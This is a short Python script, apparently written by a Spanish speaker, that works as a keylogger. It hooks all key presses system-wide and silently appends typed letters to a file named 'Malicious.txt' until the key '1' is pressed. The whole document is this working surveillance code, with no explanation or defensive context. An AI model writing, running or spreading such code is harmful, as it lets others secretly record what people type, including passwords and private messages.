import keyboard

nombre_archivo = "Malicious.txt"
tecla_para_salir = "1"

def usuario(tecleo):
    tecla_presionada = tecleo.name 
    
    if len(tecla_presionada) == 1 and tecla_presionada.isalpha():
        with open(nombre_archivo, "a") as archivo:
            archivo.write(tecla_presionada)

keyboard.on_press(usuario)
keyboard.wait(tecla_para_salir)
